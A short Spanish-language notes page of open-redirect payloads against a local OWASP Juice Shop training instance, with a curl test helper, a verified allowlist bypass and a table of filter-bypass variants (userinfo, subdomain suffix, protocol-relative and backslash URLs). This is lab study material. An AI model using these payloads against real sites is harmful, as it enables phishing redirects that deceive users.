# Payloads — open-redirect

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/07-open-redirect.md`.
> El resto de payloads de esta página no se ha ejecutado.

```bash
BASE=http://localhost:3000; OK=https://github.com/juice-shop/juice-shop
probar(){ curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -G "$BASE/redirect" --data-urlencode "to=$1"; }
probar 'https://example.com'            # control: 406
probar "$OK"                            # control: 302
probar "https://example.com/?x=$OK"     # bypass: 302 a example.com
```

## Variantes según el filtro
| Filtro | Payload |
|---|---|
| `includes` | `https://example.com/?x=<permitida>` |
| `startsWith` sin barra | `https://permitido.com.example.com` |
| Userinfo | `https://permitido.com@example.com` |
| Bloquea `http` | `//example.com` |
| Solo rutas `/` | `/\example.com` |

Primitiva: `primitives/by-class/open-redirect/`.
